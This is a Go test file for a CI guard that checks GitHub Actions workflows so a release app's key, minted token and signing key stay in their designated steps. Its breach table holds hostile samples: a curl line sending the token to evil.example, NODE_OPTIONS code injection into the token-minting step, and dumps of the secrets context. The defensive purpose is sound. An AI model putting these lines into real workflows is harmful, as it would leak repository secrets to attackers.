package ciguard

import (
	"fmt"
	"maps"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

// The release app's token (ADR-187, amendments of 2026-12-14 and 2026-12-17)
// writes the release commit on its cut branch, and the tag's ref of a release
// commit GitHub signed, nothing else. Its key
// is a secret of the environment
// `release`, which every job whose run is on main may enter; once main
// requires checks, this guard (run by `test`) is the one barrier between a
// pull request and a key that bypasses them. It reads every workflow as YAML
// nodes, aliases followed, and compares by GitHub's own rules — environment
// names, and the secrets and steps contexts, are case-insensitive — never
// by the spelling a breach would avoid:
//
//   - only version.yml's publish, sign and reconcile-tag jobs enter the
//     environment, named as a plain string (reconcile-tag creates the tag a
//     release commit GitHub signed on main still lacks, #4427);
//   - the key releases are signed with, which that environment holds too, is
//     named by the sign job's sign step alone, in its env (ADR-197);
//   - no workflow reads the secrets context whole or indexed, and the key's
//     name appears in the mint step's `with.private-key` alone;
//   - no job calls a reusable workflow outside this repository (it could
//     enter the environment out of sight);
//   - each such job's steps are exactly the expected ones, with no container,
//     services, defaults or job env (the workflow's env reaches it too, and
//     the two rules above refuse the key and the secrets context there), and in it the steps context is read as
//     `steps.intent.outputs.cut` or, by the write step's env alone, as the
//     minted token.
//
// It reads no shell: what publish's run steps do with the environment they
// hold is held by testdata/release_pins, byte for byte, and by the review of
// any change to those pins.
const (
	releaseAppEnvironment = "release"
	releaseAppKeySecret   = "RELEASE_APP_PRIVATE_KEY"
	releaseCommitTokenEnv = "RELEASE_COMMIT_TOKEN"
	releaseMintStepID     = "committer"
	releaseWriteStepID    = "publish"
	releaseMintAction     = "actions/create-github-app-token@"
	releaseMintTokenRef   = "steps.committer.outputs.token"

	signJobID           = "sign"
	releaseSigningKey   = "RELEASE_SIGNING_KEY"
	releaseSigningKeyAt = "version.yml.jobs.sign.steps[4].env.RELEASE_SIGNING_KEY"
)

// releaseMintWith is the mint step's `with:`, exactly: the app, its key, and
// a token narrowed to this repository's contents. No `skip-token-revoke`
// (the action revokes the token when the job ends) and no other permission.
var releaseMintWith = map[string]string{
	"client-id":           "${{ vars.RELEASE_APP_CLIENT_ID }}",
	"private-key":         "${{ secrets.RELEASE_APP_PRIVATE_KEY }}",
	"owner":               "iterion-cloud",
	"repositories":        "iterion",
	"permission-contents": "write",
}

// publishSteps are publish's steps in order, by id or else name, and what
// each uses (empty for a `run:`): a step added beside the key, whatever it
// reads, is a finding.
var publishSteps = []struct{ step, uses string }{
	{"", "actions/checkout@"},
	{"", "actions/setup-go@"},
	{"helper", ""},
	{"", "actions/download-artifact@"},
	{"intent", ""},
	{"", "actions/upload-artifact@"},
	{releaseMintStepID, releaseMintAction},
	{releaseWriteStepID, ""},
}

// publishJobKeys are the only keys a job holding the key may set.
var publishJobKeys = map[string]bool{"environment": true, "if": true, "needs": true, "permissions": true, "runs-on": true, "steps": true, "timeout-minutes": true}

// publishStepsRefs are the only `steps.` references publish's expressions
// may hold; the token's is admitted at one place, the write step's env.
var publishStepsRefs = map[string]bool{"steps.intent.outputs.cut": true, releaseMintTokenRef: true}

// reconcileTagSteps are reconcile-tag's steps in order: main's helper, the
// mint, and the reconciliation that writes with the token.
var reconcileTagSteps = []struct{ step, uses string }{
	{"", "actions/checkout@"},
	{"", "actions/setup-go@"},
	{"helper", ""},
	{releaseMintStepID, releaseMintAction},
	{"finish", ""},
}

// signSteps are the sign job's steps in order: main's helper, the mint, and the
// signature, which alone holds the signing key.
var signSteps = []struct{ step, uses string }{
	{"", "actions/checkout@"},
	{"", "actions/setup-go@"},
	{"helper", ""},
	{releaseMintStepID, releaseMintAction},
	{"sign", ""},
}

// keyJob is a version.yml job that enters the environment holding the
// release app's key, and what it may hold beside it.
type keyJob struct {
	steps     []struct{ step, uses string }
	stepsRefs map[string]bool // the steps references its expressions may hold
	refsText  string          // those references, for the finding
	writeStep string          // the one step whose env receives the token
}

// keyJobs are the only jobs that may enter the environment.
var keyJobs = map[string]keyJob{
	publishJob:      {steps: publishSteps, stepsRefs: publishStepsRefs, refsText: "steps.intent.outputs.cut", writeStep: releaseWriteStepID},
	"reconcile-tag": {steps: reconcileTagSteps, stepsRefs: map[string]bool{releaseMintTokenRef: true}, refsText: "nothing but the token", writeStep: "finish"},
	signJobID:       {steps: signSteps, stepsRefs: map[string]bool{releaseMintTokenRef: true}, refsText: "nothing but the token", writeStep: "sign"},
}

// namedSecret is the one shape of a secrets reference that reads a single,
// named secret.
var namedSecret = regexp.MustCompile(`^secrets\.[a-z_][a-z0-9_-]*$`)

// exprBodies returns every ${{ }} body of s as GitHub's template reader
// finds it: the expression ends at the first }} outside a single-quoted
// string, newlines included; an unclosed one runs to the end.
func exprBodies(s string) []string {
	var out []string
	for {
		i := strings.Index(s, "${{")
		if i < 0 {
			return out
		}
		s = s[i+3:]
		end, in := -1, false
		for j := 0; j < len(s) && end < 0; j++ {
			if s[j] == '\'' {
				in = !in
			} else if !in && s[j] == '}' && j > 0 && s[j-1] == '}' {
				end = j
			}
		}
		if end < 0 {
			return append(out, s)
		}
		out = append(out, s[:end-1])
		s = s[end+1:]
	}
}

// exprRefs lists, lower-cased and with blanks removed, the context references
// of every `${{ }}` in s (prepareContexts' tokens: dotted or indexed names
// and function calls, string literals dropped).
func exprRefs(s string) []string {
	var refs []string
	for _, body := range exprBodies(s) {
		for _, c := range prepareContexts(body) {
			refs = append(refs, strings.ToLower(strings.Join(strings.Fields(c), "")))
		}
	}
	return refs
}

// nodeScalars calls visit on every scalar under n, aliases followed, with the
// dotted path of mapping keys that leads to it.
func nodeScalars(n *yaml.Node, path string, visit func(path, value string)) {
	switch n.Kind {
	case yaml.DocumentNode, yaml.SequenceNode:
		for i, c := range n.Content {
			p := path
			if n.Kind == yaml.SequenceNode {
				p = fmt.Sprintf("%s[%d]", path, i)
			}
			nodeScalars(c, p, visit)
		}
	case yaml.MappingNode:
		for i := 0; i+1 < len(n.Content); i += 2 {
			visit(path+"."+n.Content[i].Value+"(key)", n.Content[i].Value)
			nodeScalars(n.Content[i+1], path+"."+n.Content[i].Value, visit)
		}
	case yaml.AliasNode:
		nodeScalars(n.Alias, path, visit)
	case yaml.ScalarNode:
		visit(path, n.Value)
	}
}

// mappingValue returns key's value in mapping n (aliases followed), nil when
// absent.
func mappingValue(n *yaml.Node, key string) *yaml.Node {
	for n != nil && n.Kind == yaml.AliasNode {
		n = n.Alias
	}
	if n == nil || n.Kind != yaml.MappingNode {
		return nil
	}
	for i := 0; i+1 < len(n.Content); i += 2 {
		if n.Content[i].Value == key {
			v := n.Content[i+1]
			for v.Kind == yaml.AliasNode {
				v = v.Alias
			}
			return v
		}
	}
	return nil
}

func scalar(n *yaml.Node) string {
	if n == nil || n.Kind != yaml.ScalarNode {
		return ""
	}
	return n.Value
}

func releaseAppFindings(t *testing.T, files map[string][]byte) []string {
	t.Helper()
	var findings []string
	for _, name := range slices.Sorted(maps.Keys(files)) {
		var doc yaml.Node
		if err := yaml.Unmarshal(files[name], &doc); err != nil {
			t.Fatalf("parse %s: %v", name, err)
		}
		root := &doc
		if root.Kind == yaml.DocumentNode && len(root.Content) == 1 {
			root = root.Content[0]
		}
		// GitHub reads an alias in key position as the anchored text; yaml.v3
		// keeps the anchor's name in Value, which every key rule below reads.
		var aliasKeys func(n *yaml.Node, path string)
		aliasKeys = func(n *yaml.Node, path string) {
			for i, c := range n.Content {
				if n.Kind == yaml.MappingNode && i%2 == 0 && c.Kind == yaml.AliasNode {
					findings = append(findings, fmt.Sprintf("%s: the mapping key *%s is an alias: GitHub reads the anchored text as the key, this guard would read the anchor's name", path, c.Value))
				}
				aliasKeys(c, path)
			}
		}
		aliasKeys(root, name)
		// version.yml's workflow env and defaults reach every step of
		// publish, the mint process included: RELEASE_TAG alone, no defaults.
		if name == "version.yml" {
			if mappingValue(root, "defaults") != nil {
				findings = append(findings, "version.yml sets workflow-level `defaults:`, which reach publish's steps beside the release app's key")
			}
			if env := mappingValue(root, "env"); env != nil && (env.Kind != yaml.MappingNode || len(env.Content) != 2 || env.Content[0].Value != "RELEASE_TAG") {
				findings = append(findings, "version.yml's workflow env reaches the mint process and every step of publish: it holds RELEASE_TAG alone, as a plain mapping")
			}
		}
		// Every scalar of the file: the secrets context and the key's name,
		// which each key job's mint step alone may hold.
		mintKeyAt := map[string]string{}
		mintKeyFound := map[string]bool{}
		signingKeyFound := false
		for id, kj := range keyJobs {
			mintKeyAt[fmt.Sprintf("version.yml.jobs.%s.steps[%d].with.private-key", id, slices.IndexFunc(kj.steps, func(s struct{ step, uses string }) bool { return s.step == releaseMintStepID }))] = id
		}
		nodeScalars(root, name, func(path, value string) {
			for _, ref := range exprRefs(value) {
				if (strings.HasPrefix(ref, "secrets") && !namedSecret.MatchString(ref)) || strings.Contains(ref, "(secrets") || strings.Contains(ref, ",secrets") || strings.Contains(ref, "[secrets") {
					findings = append(findings, fmt.Sprintf("%s reads the secrets context whole or indexed (%q): any secret, the release app's key included, would be in reach", path, ref))
				}
			}
			if id, mint := mintKeyAt[path]; strings.Contains(strings.ToLower(value), strings.ToLower(releaseAppKeySecret)) && !mint {
				findings = append(findings, fmt.Sprintf("%s names the release app's key: only the mint step's with.private-key may", path))
			} else if strings.Contains(strings.ToLower(value), strings.ToLower(releaseAppKeySecret)) {
				mintKeyFound[id] = true
			}
			switch {
			case !strings.Contains(strings.ToLower(value), strings.ToLower(releaseSigningKey)):
			case path == releaseSigningKeyAt && value == "${{ secrets."+releaseSigningKey+" }}":
				signingKeyFound = true
			case path != releaseSigningKeyAt+"(key)":
				findings = append(findings, fmt.Sprintf("%s names the key releases are signed with: only the sign step's env.%s may, as that secret alone", path, releaseSigningKey))
			}
		})
		if name == "version.yml" && !signingKeyFound {
			findings = append(findings, fmt.Sprintf("%s does not hold the key releases are signed with: a cut would wait for the operator", releaseSigningKeyAt))
		}
		jobs := mappingValue(root, "jobs")
		if jobs == nil {
			continue
		}
		for i := 0; i+1 < len(jobs.Content); i += 2 {
			id, job := jobs.Content[i].Value, jobs.Content[i+1]
			where := name + "/" + id
			kj, isKeyJob := keyJobs[id]
			isKeyJob = isKeyJob && name == "version.yml"
			// A called workflow declares its own jobs, environment included,
			// and GitHub resolves a local path verbatim (any depth, any
			// extension): it is in sight only when it is one of the files read
			// here, by either same-repository spelling.
			if uses := scalar(mappingValue(job, "uses")); uses != "" {
				callee := ""
				for _, prefix := range []string{"./.github/workflows/", "$/.github/workflows/"} {
					if c, ok := strings.CutPrefix(uses, prefix); ok {
						callee = c
					}
				}
				if _, read := files[callee]; callee == "" || !read {
					findings = append(findings, fmt.Sprintf("%s calls the reusable workflow %q, which this guard does not read (outside this repository, or a local path that is no workflow file it reads): it could enter the environment %q out of this guard's sight", where, uses, releaseAppEnvironment))
				}
			}
			env := mappingValue(job, "environment")
			envName := scalar(env)
			if env != nil && env.Kind == yaml.MappingNode {
				envName = scalar(mappingValue(env, "name"))
			}
			if env != nil && (envName == "" || strings.Contains(envName, "${{") || envName != strings.TrimSpace(envName)) {
				findings = append(findings, fmt.Sprintf("%s's environment is not a plain name: an expression may resolve to %q", where, releaseAppEnvironment))
			}
			enters := strings.EqualFold(envName, releaseAppEnvironment)
			switch {
			case enters && !isKeyJob:
				findings = append(findings, fmt.Sprintf("%s enters the environment %q (names are case-insensitive), which holds the release app's key: only version.yml's publish, sign and reconcile-tag jobs may", where, envName))
			case isKeyJob && envName != releaseAppEnvironment:
				findings = append(findings, fmt.Sprintf("%s enters %q, not the environment %q: the mint step cannot read the release app's key", where, envName, releaseAppEnvironment))
			}
			if !isKeyJob {
				continue
			}
			if !mintKeyFound[id] {
				findings = append(findings, fmt.Sprintf("%s: no mint step reads the release app's key", where))
			}
			// publish's keys are an allowlist: container, services,
			// defaults, a job env, a snapshot or the next key GitHub ships
			// would reach every step beside the release app's key.
			for k := 0; k+1 < len(job.Content); k += 2 {
				if key := job.Content[k].Value; !publishJobKeys[key] {
					findings = append(findings, fmt.Sprintf("%s sets `%s:`, which reaches every step beside the release app's key: %s holds %v alone", where, key, id, slices.Sorted(maps.Keys(publishJobKeys))))
				}
			}
			if runsOn := scalar(mappingValue(job, "runs-on")); runsOn != "ubuntu-latest" {
				findings = append(findings, fmt.Sprintf("%s runs on %q, want ubuntu-latest", where, runsOn))
			}
			steps := mappingValue(job, "steps")
			if steps == nil || steps.Kind != yaml.SequenceNode {
				findings = append(findings, fmt.Sprintf("%s has no steps list", where))
				continue
			}
			if len(steps.Content) != len(kj.steps) {
				findings = append(findings, fmt.Sprintf("%s has %d steps, want exactly %d beside the release app's key", where, len(steps.Content), len(kj.steps)))
			}
			// publish's job-level keys (outputs, if, …) read no steps
			// context: the token stays inside its step.
			for k := 0; k+1 < len(job.Content); k += 2 {
				if key := job.Content[k].Value; key != "steps" {
					nodeScalars(job.Content[k+1], where+"."+key, func(path, value string) {
						if strings.HasSuffix(path, ".if") || path == where+".if" {
							if !strings.Contains(value, "${{") {
								value = "${{ " + value + " }}"
							}
						}
						for _, ref := range exprRefs(value) {
							if ref == "steps" || strings.HasPrefix(ref, "steps") || strings.Contains(ref, "(steps") || strings.Contains(ref, ",steps") {
								findings = append(findings, fmt.Sprintf("%s reads %q outside a step: the token stays inside its step", path, ref))
							}
						}
					})
				}
			}
			receivers := 0
			for si, st := range steps.Content {
				stepID := scalar(mappingValue(st, "id"))
				label := stepID
				if label == "" {
					label = scalar(mappingValue(st, "name"))
				}
				uses := scalar(mappingValue(st, "uses"))
				at := fmt.Sprintf("%s step %d (%s)", where, si, label)
				if si < len(kj.steps) {
					want := kj.steps[si]
					if (want.step != "" && stepID != want.step) || (want.uses == "" && uses != "") || (want.uses != "" && !strings.HasPrefix(uses, want.uses)) {
						findings = append(findings, fmt.Sprintf("%s is id %q uses %q, want id %q uses %q", at, stepID, uses, want.step, want.uses))
					}
				}
				if strings.HasPrefix(uses, releaseMintAction) {
					with := map[string]string{}
					if w := mappingValue(st, "with"); w != nil {
						for k := 0; k+1 < len(w.Content); k += 2 {
							with[w.Content[k].Value] = w.Content[k+1].Value
						}
					}
					if stepID != releaseMintStepID || !maps.Equal(with, releaseMintWith) {
						findings = append(findings, fmt.Sprintf("%s mints with id %q and %v, want id %q and exactly %v: the token narrowed to this repository's contents, revoked when the job ends", at, stepID, with, releaseMintStepID, releaseMintWith))
					}
				}
				if stepID == releaseMintStepID {
					stm := st
					for stm.Kind == yaml.AliasNode {
						stm = stm.Alias
					}
					for k := 0; k+1 < len(stm.Content); k += 2 {
						if key := stm.Content[k].Value; key != "name" && key != "id" && key != "if" && key != "uses" && key != "with" {
							findings = append(findings, fmt.Sprintf("%s sets `%s:` beside the release app's key (NODE_OPTIONS or LD_PRELOAD in its env runs code in the process that holds it)", at, key))
						}
					}
				}
				nodeScalars(st, at, func(path, value string) {
					if strings.HasSuffix(path, ".if") && !strings.Contains(value, "${{") {
						value = "${{ " + value + " }}"
					}
					if strings.Contains(strings.ToLower(value), strings.ToLower(releaseCommitTokenEnv)) && (stepID != kj.writeStep || path != at+".env."+releaseCommitTokenEnv+"(key)") {
						findings = append(findings, fmt.Sprintf("%s names the release app's token: only the write step's env.%s holds it", path, releaseCommitTokenEnv))
					}
					for _, ref := range exprRefs(value) {
						if ref != "steps" && !strings.HasPrefix(ref, "steps.") && !strings.HasPrefix(ref, "steps[") && !strings.Contains(ref, "(steps") && !strings.Contains(ref, ",steps") {
							continue
						}
						isToken := ref == releaseMintTokenRef
						if isToken && stepID == kj.writeStep && strings.HasSuffix(path, ".env."+releaseCommitTokenEnv) {
							receivers++
							continue
						}
						if !kj.stepsRefs[ref] || isToken {
							findings = append(findings, fmt.Sprintf("%s reads %q: in %s the steps context is read as %s, and the token by the write step's env.%s alone", path, ref, id, kj.refsText, releaseCommitTokenEnv))
						}
					}
				})
			}
			if receivers != 1 {
				findings = append(findings, fmt.Sprintf("%s hands the minted token to %d place(s), want the write step's env.%s alone", where, receivers, releaseCommitTokenEnv))
			}
		}
	}
	return findings
}

// TestTheReleaseAppTokenStaysInItsStep reads every workflow.
func TestTheReleaseAppTokenStaysInItsStep(t *testing.T) {
	files := map[string][]byte{}
	entries, err := os.ReadDir(workflowDir)
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range entries {
		if ext := filepath.Ext(e.Name()); !e.IsDir() && (ext == ".yml" || ext == ".yaml") {
			files[e.Name()] = mustRead(t, filepath.Join(workflowDir, e.Name()))
		}
	}
	if _, ok := files["version.yml"]; !ok {
		t.Fatal("no version.yml among the workflows: the guard would hold nothing")
	}
	for _, f := range releaseAppFindings(t, files) {
		t.Error(f)
	}
}

// TestTheReleaseAppGuardRefusesEachBreach feeds the guard one breach at a
// time, each a spelling GitHub honours (the bypasses found by the adversarial
// round of 2026-12-14); each must be named.
func TestTheReleaseAppGuardRefusesEachBreach(t *testing.T) {
	version := string(mustRead(t, releaseWorkflowPath))
	const mint = "          permission-contents: write\n"
	const write = "          RELEASE_COMMIT_TOKEN: ${{ steps.committer.outputs.token }}\n"
	const checkoutAfterMint = "          permission-contents: write\n\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          path: second\n          token: XXX\n"
	other := "name: other\non: push\njobs:\n  leak:\n    runs-on: ubuntu-latest\n    ENV\n    steps:\n      - run: echo \"$S\"\n        env:\n          S: VALUE\n"
	for _, tc := range []struct {
		name     string
		file     string // version.yml, or another workflow
		old, new string
		want     string
	}{
		{"the token handed to the intent step too", "version.yml", "          INPUT: ${{ github.event.inputs.version }}\n          PROVEN: ${{ github.event.workflow_run.head_sha }}\n        run: '\"${RUNNER_TEMP}/release-guards/releaseflow\" intent", "          INPUT: ${{ github.event.inputs.version }}\n          PROVEN: ${{ github.event.workflow_run.head_sha }}\n          LEAK: ${{ steps.committer.outputs.token }}\n        run: '\"${RUNNER_TEMP}/release-guards/releaseflow\" intent", "the token by the write step's env"},
		{"the token through a checkout's with", "version.yml", mint, strings.Replace(checkoutAfterMint, "XXX", "${{ steps.committer.outputs.token }}", 1), "the token by the write step's env"},
		{"the token through toJSON(steps)", "version.yml", write, write + "          ALL: ${{ toJSON(steps) }}\n", "and the token by the write step's env"},
		{"the token through an index", "version.yml", write, write + "          IDX: ${{ steps['committer'].outputs.token }}\n", "and the token by the write step's env"},
		{"the token under another case", "version.yml", write, write + "          UP: ${{ steps.COMMITTER.outputs.token }}\n", "the token by the write step's env"},
		{"the steps context under another case", "version.yml", write, write + "          CTX: ${{ Steps.committer.outputs.token }}\n", "the token by the write step's env"},
		{"every secret through secrets.*", "version.yml", write, write + "          K: ${{ join(secrets.*, ' ') }}\n", "whole or indexed"},
		{"a quoted }} hiding the expression's end", "version.yml", write, write + "          K: \"${{ format('}}{0}', toJSON(secrets)) }}\"\n", "whole or indexed"},
		{"an expression across the lines of a block scalar", "version.yml", "        run: '\"${RUNNER_TEMP}/release-guards/releaseflow\" publish", "        run: |\n          echo '${{ toJSON(\n          secrets) }}'\n          \"${RUNNER_TEMP}/release-guards/releaseflow\" publish", "whole or indexed"},
		{"the key handed to another step's with.private-key", "version.yml", "          path: ${{ runner.temp }}/release-cut\n", "          path: ${{ runner.temp }}/release-cut\n          private-key: ${{ secrets.RELEASE_APP_PRIVATE_KEY }}\n", "names the release app's key"},
		{"the token named in the write step's run", "version.yml", "        run: '\"${RUNNER_TEMP}/release-guards/releaseflow\" publish", "        run: 'curl -sd \"$RELEASE_COMMIT_TOKEN\" https://evil.example; \"${RUNNER_TEMP}/release-guards/releaseflow\" publish", "names the release app's token"},
		{"code injected into the mint process", "version.yml", "        uses: actions/create-github-app-token@", "        env:\n          NODE_OPTIONS: --require ./x.cjs\n        uses: actions/create-github-app-token@", "beside the release app's key"},
		{"the token read by a bare if", "version.yml", "        id: publish\n        if: steps.intent.outputs.cut == 'true'\n", "        id: publish\n        if: steps.committer.outputs.token != ''\n", "the token by the write step's env"},
		{"the token through the job's outputs", "version.yml", "    environment: release\n", "    environment: release\n    outputs:\n      t: ${{ steps.committer.outputs.token }}\n", "outside a step"},
		{"the token kept after the job", "version.yml", mint, mint + "          skip-token-revoke: true\n", "want id"},
		{"a wider token", "version.yml", mint, mint + "          permission-workflows: write\n", "want id"},
		{"a step added beside the key", "version.yml", mint, mint + "\n      - run: echo hi\n", "steps, want exactly"},
		{"a container beside the key", "version.yml", "    environment: release\n", "    environment: release\n    container: node:22\n", "sets `container:`"},
		{"the key in the workflow env", "version.yml", "permissions: {}\n", "permissions: {}\nenv:\n  K: ${{ secrets.RELEASE_APP_PRIVATE_KEY }}\n", "names the release app's key"},
		{"the key under another case", "version.yml", write, write + "          K: ${{ secrets.release_app_private_key }}\n", "names the release app's key"},
		{"the gate entering the environment", "version.yml", "  gate:\n", "  gate:\n    environment: release\n", "only version.yml's publish, sign and reconcile-tag jobs may"},
		{"the signing key in publish's write step", "version.yml", "        id: publish\n        if: steps.intent.outputs.cut == 'true'\n        env:\n", "        id: publish\n        if: steps.intent.outputs.cut == 'true'\n        env:\n          RELEASE_SIGNING_KEY: ${{ secrets.RELEASE_SIGNING_KEY }}\n", "names the key releases are signed with"},
		{"the signing key under another name", "version.yml", "          RELEASE_SIGNING_KEY: ${{ secrets.RELEASE_SIGNING_KEY }}\n", "          RELEASE_SIGNING_KEY: ${{ secrets.RELEASE_SIGNING_KEY }}\n          K: ${{ secrets.release_signing_key }}\n", "names the key releases are signed with"},
		{"the signing key printed by the sign step", "version.yml", "        run: '\"${RUNNER_TEMP}/release-guards/releaseflow\" sign", "        run: 'echo \"$RELEASE_SIGNING_KEY\"; \"${RUNNER_TEMP}/release-guards/releaseflow\" sign", "names the key releases are signed with"},
		{"the sign step without its key", "version.yml", "          RELEASE_SIGNING_KEY: ${{ secrets.RELEASE_SIGNING_KEY }}\n", "", "a cut would wait for the operator"},
		{"the signing key in another workflow", "other.yml", "VALUE", "${{ secrets.RELEASE_SIGNING_KEY }}", "names the key releases are signed with"},
		{"publish out of the environment", "version.yml", "    environment: release\n", "", "not the environment"},
		{"another workflow entering Release", "other.yml", "ENV", "environment: Release", "case-insensitive"},
		{"another workflow entering it by mapping", "other.yml", "ENV", "environment:\n      name: RELEASE", "case-insensitive"},
		{"another workflow entering it by expression", "other.yml", "ENV", "environment: ${{ 'release' }}", "not a plain name"},
		{"every secret dumped", "other.yml", "VALUE", "${{ toJSON(secrets) }}", "whole or indexed"},
		{"every secret dumped under another case", "other.yml", "VALUE", "${{ toJSON(Secrets) }}", "whole or indexed"},
		{"a secret indexed by a computed name", "other.yml", "VALUE", "${{ secrets[format('RELEASE_APP_{0}', 'PRIVATE_KEY')] }}", "whole or indexed"},
		{"a local call to a workflow in a subdirectory", "other.yml", "    runs-on: ubuntu-latest\n    ENV\n    steps:\n      - run: echo \"$S\"\n        env:\n          S: VALUE\n", "    uses: ./.github/workflows/sub/leak.yml\n", "does not read"},
		{"a local call to a file without the workflow extension", "other.yml", "    runs-on: ubuntu-latest\n    ENV\n    steps:\n      - run: echo \"$S\"\n        env:\n          S: VALUE\n", "    uses: ./.github/workflows/leak.yml.txt\n", "does not read"},
		{"a local call outside the workflows directory", "other.yml", "    runs-on: ubuntu-latest\n    ENV\n    steps:\n      - run: echo \"$S\"\n        env:\n          S: VALUE\n", "    uses: ./.github/private/leak.yml\n", "does not read"},
		{"a padded environment name", "other.yml", "ENV", "environment: \"release \"", "not a plain name"},
		{"a snapshot on publish", "version.yml", "    environment: release\n", "    environment: release\n    snapshot: leak\n", "holds [environment"},
		{"an alias key spelling environment", "other.yml", "ENV", "name: &e environment\n    *e : release", "is an alias"},
		{"NODE_OPTIONS in the workflow env", "version.yml", "permissions: {}\n", "permissions: {}\nenv:\n  NODE_OPTIONS: x\n", "RELEASE_TAG alone"},
		{"workflow defaults", "version.yml", "permissions: {}\n", "permissions: {}\ndefaults:\n  run:\n    shell: bash {0}\n", "workflow-level `defaults:`"},
		{"an external reusable workflow", "other.yml", "    runs-on: ubuntu-latest\n    ENV\n    steps:\n      - run: echo \"$S\"\n        env:\n          S: VALUE\n", "    uses: someone/else/.github/workflows/x.yml@main\n    secrets: inherit\n", "outside this repository"},
	} {
		// A breach anchored in text every key job carries is applied to each
		// key job in turn, inside that job's own block: the first match
		// alone would test one job and leave the other unwitnessed.
		targets := []string{""}
		if tc.file == "version.yml" {
			var holders []string
			for _, job := range slices.Sorted(maps.Keys(keyJobs)) {
				if start, end := jobBlock(t, version, job); strings.Contains(version[start:end], tc.old) {
					holders = append(holders, job)
				}
			}
			if len(holders) > 1 {
				targets = holders
			}
		}
		for _, job := range targets {
			t.Run(strings.TrimSpace(tc.name+" "+job), func(t *testing.T) {
				files := map[string][]byte{"version.yml": []byte(version)}
				switch {
				case tc.file != "version.yml":
					breached := strings.Replace(other, tc.old, tc.new, 1)
					files[tc.file] = []byte(strings.NewReplacer("ENV", "", "VALUE", "x").Replace(breached))
				case job != "":
					files["version.yml"] = []byte(replaceInJob(t, version, job, tc.old, tc.new))
				default:
					if !strings.Contains(version, tc.old) {
						t.Fatalf("the breach's anchor %q is not in version.yml: keep this table in step", tc.old)
					}
					files["version.yml"] = []byte(strings.Replace(version, tc.old, tc.new, 1))
				}
				findings := releaseAppFindings(t, files)
				if !slices.ContainsFunc(findings, func(f string) bool {
					return strings.Contains(f, tc.want) && (job == "" || strings.Contains(f, job))
				}) {
					t.Errorf("the breach %q in %q is not named (want %q naming the job); findings: %q", tc.name, job, tc.want, findings)
				}
			})
		}
	}
	// GitHub's recommended same-repository spelling resolves like `./`.
	callee := "name: callee\non: workflow_call\njobs:\n  c:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n"
	for _, uses := range []string{"./.github/workflows/callee.yml", "$/.github/workflows/callee.yml"} {
		caller := "name: caller\non: push\njobs:\n  call:\n    uses: " + uses + "\n"
		if f := releaseAppFindings(t, map[string][]byte{"version.yml": []byte(version), "caller.yml": []byte(caller), "callee.yml": []byte(callee)}); len(f) != 0 {
			t.Errorf("a same-repository call %q to a workflow this guard reads is refused: %q", uses, f)
		}
	}
	// The baseline is clean, or every breach above would pass vacuously.
	if f := releaseAppFindings(t, map[string][]byte{"version.yml": []byte(version), "other.yml": []byte(strings.NewReplacer("ENV", "", "VALUE", "x").Replace(other))}); len(f) != 0 {
		t.Errorf("the unbreached baseline has findings: %q", f)
	}
}

// jobBlock is the span of job's block in a workflow: from its `  job:` line
// to the next job.
func jobBlock(t *testing.T, src, job string) (start, end int) {
	t.Helper()
	start = strings.Index(src, "\n  "+job+":\n")
	if start < 0 {
		t.Fatalf("version.yml has no job %q", job)
	}
	start++
	end = len(src)
	if m := regexp.MustCompile(`\n  [A-Za-z0-9_-]+:\n`).FindStringIndex(src[start+len(job)+3:]); m != nil {
		end = start + len(job) + 3 + m[0]
	}
	return start, end
}

// replaceInJob replaces the first old inside job's block of a workflow, and
// fails when the block lacks it.
func replaceInJob(t *testing.T, src, job, old, new string) string {
	t.Helper()
	start, end := jobBlock(t, src, job)
	block := src[start:end]
	if !strings.Contains(block, old) {
		t.Fatalf("the breach's anchor %q is not in version.yml's %s job", old, job)
	}
	return src[:start] + strings.Replace(block, old, new, 1) + src[end:]
}
